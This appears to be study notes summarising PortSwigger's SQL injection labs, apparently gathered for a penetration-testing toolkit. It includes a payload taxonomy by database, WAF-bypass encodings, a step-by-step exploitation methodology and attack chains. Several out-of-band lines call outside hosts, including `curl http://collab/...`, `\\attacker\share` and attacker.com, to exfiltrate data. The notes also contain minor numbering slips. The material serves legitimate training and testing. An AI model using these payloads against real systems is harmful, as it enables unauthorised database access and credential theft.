# SQL Injection — PortSwigger Research Summary

**Source:** PortSwigger Web Security Academy — SQL Injection (18 labs)
**Accessed:** 2026-12-03
**Classification:** PRIMARY (official training platform with reproducible labs)
**URL:** https://portswigger.net/web-security/sql-injection

---

## Lab Inventory (18 Labs)

| # | Lab Title | Level | Key Technique | Category |
|---|---|---|---|---|
| 1 | SQL injection vulnerability in WHERE clause allowing retrieval of hidden data | Apprentice | `' OR 1=1--` | Classic In-Band |
| 2 | SQL injection vulnerability allowing login bypass | Apprentice | `administrator'--` | Classic In-Band |
| 3 | SQL injection UNION attack, determining the number of columns | Practitioner | NULL method / ORDER BY | UNION |
| 4 | SQL injection UNION attack, finding a column containing text | Practitioner | Swap NULLs for strings | UNION |
| 5 | SQL injection UNION attack, retrieving data from other tables | Practitioner | `UNION SELECT username, password FROM users--` | UNION |
| 6 | SQL injection UNION attack, retrieving multiple values in one column | Practitioner | String concatenation (`||`) | UNION |
| 7 | SQL injection attack, querying the database type and version on Oracle | Practitioner | `SELECT banner FROM v$version` | DB Enumeration |
| 8 | SQL injection attack, querying the database type and version on MySQL/Microsoft | Practitioner | `SELECT @@version` | DB Enumeration |
| 9 | SQL injection attack, listing the database contents on non-Oracle | Practitioner | `information_schema.tables/columns` | DB Enumeration |
| 10 | SQL injection attack, listing the database contents on Oracle | Practitioner | `all_tables` + `all_tab_columns` | DB Enumeration |
| 11 | Blind SQL injection with conditional responses | Practitioner | "Welcome back" as boolean oracle | Blind Boolean |
| 12 | Blind SQL injection with conditional errors | Practitioner | `CASE WHEN ... THEN TO_CHAR(1/0)` | Blind Error |
| 13 | Blind SQL injection with time delays | Practitioner | `pg_sleep(10)` | Blind Time |
| 14 | Blind SQL injection with time delays and information retrieval | Practitioner | `CASE WHEN ... THEN pg_sleep(10)` | Blind Time |
| 15 | Blind SQL injection with out-of-band interaction | Practitioner | Oracle XXE via `EXTRACTVALUE` + `SYSTEM` | OOB |
| 16 | Blind SQL injection with out-of-band data exfiltration | Practitioner | DNS exfiltration via Collaborator | OOB |
| 17 | SQL injection with filter bypass via XML encoding | Expert | Hackvertor hex entity encoding | WAF Bypass |
| 19 | Visible error-based SQL injection | Expert | `CAST((SELECT ...) AS int)` | Error-Based |

**Note:** Lab 18 is missing from the published lists; total confirmed = 18 labs.

---

## Technique Taxonomy

### 1. Classic In-Band (Error/Union)
- **WHERE clause injection** — `' OR 1=1--` to bypass filters, retrieve hidden data
- **Login bypass** — `administrator'--` comments out password check
- **UNION attacks** — Column count via `NULL`/`ORDER BY`, text column identification, cross-table retrieval
- **String concatenation** — `||` (Oracle/PostgreSQL), `CONCAT()` (MySQL), `+` (SQL Server) for single-column exfiltration

### 2. Database Enumeration (Fingerprinting)
| DBMS | Version Query | Schema Queries |
|---|---|---|
| Oracle | `SELECT banner FROM v$version` | `all_tables`, `all_tab_columns` (requires `FROM DUAL`) |
| MySQL | `SELECT @@version` | `information_schema.tables`, `information_schema.columns` |
| PostgreSQL | `SELECT version()` | `information_schema.tables`, `information_schema.columns` |
| SQL Server | `SELECT @@version` | `INFORMATION_SCHEMA.TABLES`, `INFORMATION_SCHEMA.COLUMNS` |
| SQLite | `SELECT sqlite_version()` | `sqlite_master` |

### 3. UNION Attack Methodology
1. **Determine column count** — `ORDER BY n` (error on n+1) or `NULL,NULL,NULL...` (error on count mismatch)
2. **Find text-compatible columns** — Replace NULLs with `'test'` one at a time
3. **Retrieve data** — `UNION SELECT col1, col2 FROM target_table--`
4. **Single-column exfiltration** — Concatenate: `username || ':' || password` (Oracle/PG), `CONCAT(user, ':', pass)` (MySQL), `user + ':' + pass` (SQL Server)

### 4. Blind SQL Injection
| Type | Oracle | PostgreSQL | MySQL | SQL Server |
|---|---|---|---|---|
| **Boolean** | `CASE WHEN condition THEN 1 ELSE 0 END` | `CASE WHEN cond THEN 1 ELSE 0 END` | `IF(cond,1,0)` | `CASE WHEN cond THEN 1 ELSE 0 END` |
| **Time** | `DBMS_PIPE.RECEIVE_MESSAGE('a',10)` | `pg_sleep(10)` | `SLEEP(10)` | `WAITFOR DELAY '0:0:10'` |
| **Error** | `TO_CHAR(1/0)` in CASE | `CAST(1/0 AS int)` | `CAST(1/0 AS UNSIGNED)` | `CAST(1/0 AS int)` |
| **OOB** | `UTL_HTTP.REQUEST('http://collab')` | `COPY (SELECT ...) TO PROGRAM 'curl collab'` | `LOAD_FILE('\\\\collab\\a')` | `xp_dirtree '\\\\collab\\a'` |

### 5. Out-of-Band (OAST) Techniques
- **Oracle** — `EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://collab/">%remote;]>'), '/l')` via XXE
- **PostgreSQL** — `COPY (SELECT ...) TO PROGRAM 'curl http://collab/$(SELECT ...)'`
- **MySQL** — `LOAD_FILE('\\\\attacker\\share')` or `SELECT ... INTO OUTFILE`
- **SQL Server** — `xp_dirtree '\\\\attacker\\share'`, `OPENROWSET`
- **DNS Exfiltration** — Embed query in subdomain: `SELECT password FROM users WHERE username='admin'` → `attacker.com`

### 6. WAF/Filter Bypass Techniques
| Technique | Example | Context |
|---|---|---|
| **XML/Hex Encoding** | `&#x27;&#x4f;&#x52;&#x20;&#x31;&#x3d;&#x31;` for `' OR 1=1` | XML/JSON parsers |
| **Comment Variations** | `#`, `-- -`, `;--`, `/*...*/` | Comment termination |
| **Case Variation** | `UnIoN SeLeCt` | Case-insensitive filters |
| **Inline Comments** | `UNION/**/SELECT` | Space replacement |
| **Encoding Layers** | Double URL encode, Unicode, Hex | Multi-layer filters |
| **Hackvertor XML Entities** | `&#x27;&#x4f;&#x52;` | Burp extension for XML entity encoding |

### 7. Error-Based Extraction
- **Visible Error** — `CAST((SELECT password FROM users WHERE username='admin') AS int)` — error message contains data
- **Conditional Error** — `CASE WHEN (SELECT SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE 'ok' END` — error on true

### 8. Second-Order SQL Injection
- Injection stored in one context (e.g., registration), executed in another (e.g., password reset)
- Test by injecting in profile fields, then triggering downstream usage

---

## ORM Injection (Emerging)
- **Hibernate/HQL** — `FROM User WHERE name = 'admin' OR 1=1`
- **Entity Framework/LINQ** — `.Where(u => u.Name == input)` with crafted input
- **Django ORM** — `User.objects.filter(name__contains=input)` with `__contains` injection
- **Sequelize/TypeORM** — Raw query building with user input

---

## Detection Methodology

### Automated
1. **Error-based** — Inject `'`, `"`, `)`, `;`, `--` and monitor for SQL errors
2. **Boolean** — Compare responses for `' OR 1=1--` vs `' OR 1=2--`
3. **Time** — Inject `SLEEP(5)` / `pg_sleep(5)` / `WAITFOR DELAY '0:0:5'`
4. **OOB** — Inject Collaborator payloads, monitor DNS/HTTP callbacks

### Manual
1. **Parameter mapping** — Identify all input vectors (GET, POST, headers, cookies, JSON)
2. **Context analysis** — Determine query structure (WHERE, ORDER BY, LIMIT, JOIN)
3. **Database fingerprinting** — Error messages, version queries, comment syntax
4. **Schema mapping** — `information_schema` enumeration for table/column discovery

---

## Exploitation Methodology (Step-by-Step)

### Phase 1: Discovery
1. Enumerate all input parameters (query, body, headers, cookies, path)
2. Inject single quote `'` and observe error/behavior change
3. Identify injectable parameters

### Phase 2: Fingerprinting
1. Determine DBMS via error messages, version queries, comment syntax
2. Test comment syntax: `--`, `#`, `/*`, `;--`
3. Determine query context (WHERE, ORDER BY, LIMIT, INSERT, UPDATE, DELETE)

### Phase 3: Exploitation
1. **In-band** — UNION attack for data retrieval
2. **Blind Boolean** — Character-by-character extraction via conditional responses
3. **Blind Time** — Time-based extraction when no visible difference
4. **OOB** — DNS/HTTP exfiltration when blind channels unavailable

### Phase 4: Post-Exploitation
1. Enumerate schema → tables → columns → data
2. Identify sensitive data (credentials, PII, tokens)
3. Assess privilege escalation (admin bypass, file read/write)

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Error-based | SQL error message contains injected payload or extracted data |
| Union | Retrieved data matches expected schema/content |
| Blind Boolean | Differential response between true/false conditions |
| Blind Time | Measurable delay (> threshold) on true condition |
| OOB | Collaborator receives DNS/HTTP callback with injected data |
| Error-based | Database error message leaks injected/extracted data |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| Error message on malformed input | Input validation rejects but doesn't execute |
| Time delay on heavy query | No injected payload, just slow query |
| OOB callback from unrelated service | Verify payload uniqueness |
| Error on type mismatch | Input type validation (e.g., numeric expected) |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| SQLi → Auth Bypass | Login form SQLi | Admin session | Full account takeover |
| SQLi → RCE | File write via `INTO OUTFILE` | Webshell | Server compromise |
| SQLi → SSRF | DB link / `LOAD_FILE` | Internal network access | Cloud metadata, internal services |
| SQLi → PrivEsc | User enumeration | Password hash cracking | Privilege escalation |
| Blind SQLi → OOB → Data Exfil | Blind boolean/time | DNS exfiltration | Full database dump |

---

## Remediation

| Layer | Control |
|---|---|
| **Code** | Parameterized queries / prepared statements (never string concatenation) |
| **ORM** | Use ORM query builders, avoid raw SQL |
| **Input** | Allowlist validation for expected formats |
| **DB** | Least privilege DB accounts, disable dangerous functions (`xp_cmdshell`, `UTL_FILE`) |
| **WAF** | SQLi signatures, but not sole defense |
| **Monitoring** | Log failed queries, error rates, unusual result set sizes |

---

## References

1. PortSwigger Web Security Academy — SQL Injection (18 labs) — https://portswigger.net/web-security/sql-injection
2. OWASP SQL Injection Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
3. OWASP Testing Guide v4.2 — SQL Injection Testing (WSTG-INPV-05)
4. CWE-89: Improper Neutralization of Special Elements used in an SQL Command
5. Hackvertor Burp Extension — https://portswigger.net/bappstore/entries/hackvertor

---

## Evidence Gap Analysis

| Area | Covered | Gap |
|---|---|---|
| Classic In-Band | ✅ 2 labs | — |
| UNION Attacks | ✅ 4 labs | — |
| DB Enumeration | ✅ 4 labs | — |
| Blind Boolean | ✅ 2 labs | — |
| Blind Time | ✅ 2 labs | — |
| OOB | ✅ 2 labs | — |
| WAF Bypass | ✅ 1 lab | More techniques needed |
| Error-Based | ✅ 1 lab | More contexts needed |
| Second-Order | ❌ 0 labs | Need research |
| ORM Injection | ❌ 0 labs | Need research |
| NoSQL Injection | ❌ 0 labs | Separate skill needed |
| GraphQL SQLi | ❌ 0 labs | GraphQL skill |

---

## Next Steps for Skill Enhancement

1. Add `references/portswigger-sqli-labs.md` with full lab walkthroughs
2. Add `payloads/sqli-payloads.md` with categorized payloads by DBMS/context
3. Add `methodology/sqli-testing-methodology.md` with step-by-step workflow
4. Add `chains/sqli-chains.md` with documented attack chains
5. Add `payloads/waf-bypass-payloads.md` for filter evasion
5. Create `tests/sqli-test-cases.md` with positive/negative test cases
6. Link HackerOne disclosed reports for real-world evidence
